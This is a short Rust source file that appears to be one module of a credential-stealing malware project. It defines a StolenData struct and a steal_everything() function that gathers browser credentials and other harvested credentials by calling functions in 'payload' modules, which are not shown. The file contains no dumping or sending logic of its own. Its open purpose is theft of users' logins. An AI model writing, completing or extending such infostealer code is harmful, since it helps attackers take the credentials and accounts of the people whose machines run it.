use serde::Serialize;

#[derive(Serialize)]
pub struct StolenData {
    pub browser_creds: Vec<crate::payload::browser_dump::BrowserCred>,
    pub harvest: crate::payload::credential_harvest::HarvestData,
}

pub fn steal_everything() -> StolenData {
    StolenData {
        browser_creds: crate::payload::browser_dump::dump_all_credentials(),
        harvest: crate::payload::credential_harvest::harvest_all(),
    }
}
